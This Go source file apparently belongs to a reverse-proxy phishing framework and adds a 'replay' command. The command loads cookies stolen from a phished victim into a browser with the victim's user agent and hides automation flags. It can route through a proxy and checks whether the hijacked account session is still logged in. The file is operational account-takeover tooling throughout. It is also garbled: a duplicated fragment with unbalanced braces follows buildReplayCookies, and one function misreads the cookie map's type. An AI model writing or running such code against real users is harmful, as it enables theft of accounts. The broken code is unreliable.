package core

import (
"fmt"
"os"
"strings"
"time"

"github.com/go-rod/rod"
"github.com/go-rod/rod/lib/launcher"
"github.com/go-rod/rod/lib/proto"
"github.com/sys/engine/log"
)

// ReplayOptions configures a single session replay run.
type ReplayOptions struct {
Headless   bool          // default true — batch verification
TargetURL  string        // optional override; defaults to phishlet/auth-url
Screenshot string        // optional output path
ProxyURL   string        // optional proxy override (SOCKS5/HTTP)
KeepAlive  time.Duration // headed mode: how long to keep browser open
}

// ReplaySession loads the captured session, launches a browser with the
// captured cookies + UA, navigates to the target, and reports whether the
// session is still authenticated.
func (p *HttpProxy) ReplaySession(sessionID string, opts ReplayOptions) error {
var s *Session
if live, ok := p.sessions[sessionID]; ok {
s = live
} else {
return fmt.Errorf("replay: session %q not found (use `sessions` to list)", sessionID)
}

if len(s.CookieTokens) == 0 {
return fmt.Errorf("replay: session %q has no cookies captured", sessionID)
}

cookies := buildReplayCookies(s)
if len(cookies) == 0 {
return fmt.Errorf("replay: session %q — no usable cookie values", sessionID)
}

targetURL := opts.TargetURL
if targetURL == "" {
targetURL = p.replayDefaultURL(s)
}
if targetURL == "" {
return fmt.Errorf("replay: no target URL — pass one: replay %s https://target.example.com", sessionID)
}

// launch chromium
l := launcher.New().
Headless(opts.Headless).
Set("user-agent", sessionUserAgent(s)).
Set("disable-blink-features", "AutomationControlled").
Set("no-sandbox").
Set("disable-dev-shm-usage")

if opts.ProxyURL != "" {
l = l.Proxy(opts.ProxyURL)
}

controlURL, err := l.Launch()
if err != nil {
return fmt.Errorf("replay: launch chromium: %w", err)
}
defer l.Cleanup()

browser := rod.New().ControlURL(controlURL)
if err := browser.Connect(); err != nil {
return fmt.Errorf("replay: connect: %w", err)
}
defer browser.Close()

page, err := browser.Page(proto.TargetCreateTarget{URL: "about:blank"})
if err != nil {
return fmt.Errorf("replay: new page: %w", err)
}

if err := page.SetCookies(cookies); err != nil {
return fmt.Errorf("replay: set cookies: %w", err)
}

log.Info("replay: %d cookies set, navigating to %s", len(cookies), targetURL)
if err := page.Navigate(targetURL); err != nil {
return fmt.Errorf("replay: navigate: %w", err)
}
if err := page.WaitLoad(); err != nil {
log.Warning("replay: wait load: %s", err)
}
time.Sleep(2 * time.Second) // let SPA hydrate

info, err := page.Info()
if err == nil {
log.Info("replay: landed at %s — title: %q", info.URL, info.Title)
if isLoginURL(info.URL) {
log.Warning("replay: BOUNCED to login page — jar invalid/expired, IP-bound, or device-bound")
} else {
log.Info("replay: SUCCESS — session authenticated")
}
}

if opts.Screenshot != "" {
if data, err := page.Screenshot(false, nil); err != nil {
log.Warning("replay: screenshot: %s", err)
} else if err := os.WriteFile(opts.Screenshot, data, 0644); err != nil {
log.Warning("replay: write screenshot: %s", err)
} else {
log.Info("replay: screenshot saved to %s", opts.Screenshot)
}
}

if !opts.Headless {
keep := opts.KeepAlive
if keep == 0 {
keep = 30 * time.Minute
}
log.Info("replay: browser open — closing in %s (Ctrl-C to close now)", keep)
time.Sleep(keep)
}
return nil
}

// buildReplayCookies converts the session cookie jar to rod's cookie form.
func buildReplayCookies(s *Session) []*proto.NetworkCookieParam {
var out []*proto.NetworkCookieParam
for domain, cookies := range s.CookieTokens {
for _, ct := range cookies {
if ct == nil || ct.Value == "" {
continue
}
c := &proto.NetworkCookieParam{
Name:     ct.Name,
Value:    ct.Value,
Domain:   domain,
Path:     "/",
Secure:   true,
HTTPOnly: ct.HttpOnly,
}
if ct.Path != "" {
c.Path = ct.Path
}
if !ct.Expires.IsZero() {
c.Expires = float64(ct.Expires.Unix())
}
out = append(out, c)
}
}
return out
}
c := &proto.NetworkCookieParam{
Name:     ct.Name,
Value:    ct.Value,
Domain:   ct.Domain,
Path:     ct.Path,
Secure:   true,
HTTPOnly: ct.HttpOnly,
}
if c.Path == "" {
c.Path = "/"
}
if !ct.Expires.IsZero() {
c.Expires = float64(ct.Expires.Unix())
}
out = append(out, c)
}
return out
}

// replayDefaultURL picks a default navigation target for the session.
// Tries: session's redirect URL, then the first auth URL of the phishlet,
// then https://<cookie-domain>. Operators can override with `replay <id> <url>`.
func (p *HttpProxy) replayDefaultURL(s *Session) string {
if s.RedirectURL != "" {
return s.RedirectURL
}
for _, ct := range s.CookieTokens {
if ct != nil && ct.Domain != "" {
d := strings.TrimPrefix(ct.Domain, ".")
return "https://" + d + "/"
}
}
return ""
}

func sessionUserAgent(s *Session) string {
if s.UserAgent != "" {
return s.UserAgent
}
return "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
}

func isLoginURL(u string) bool {
lu := strings.ToLower(u)
for _, kw := range []string{"/login", "/signin", "/sign-in", "/auth", "/sso", "/account/login"} {
if strings.Contains(lu, kw) {
return true
}
}
return false
}
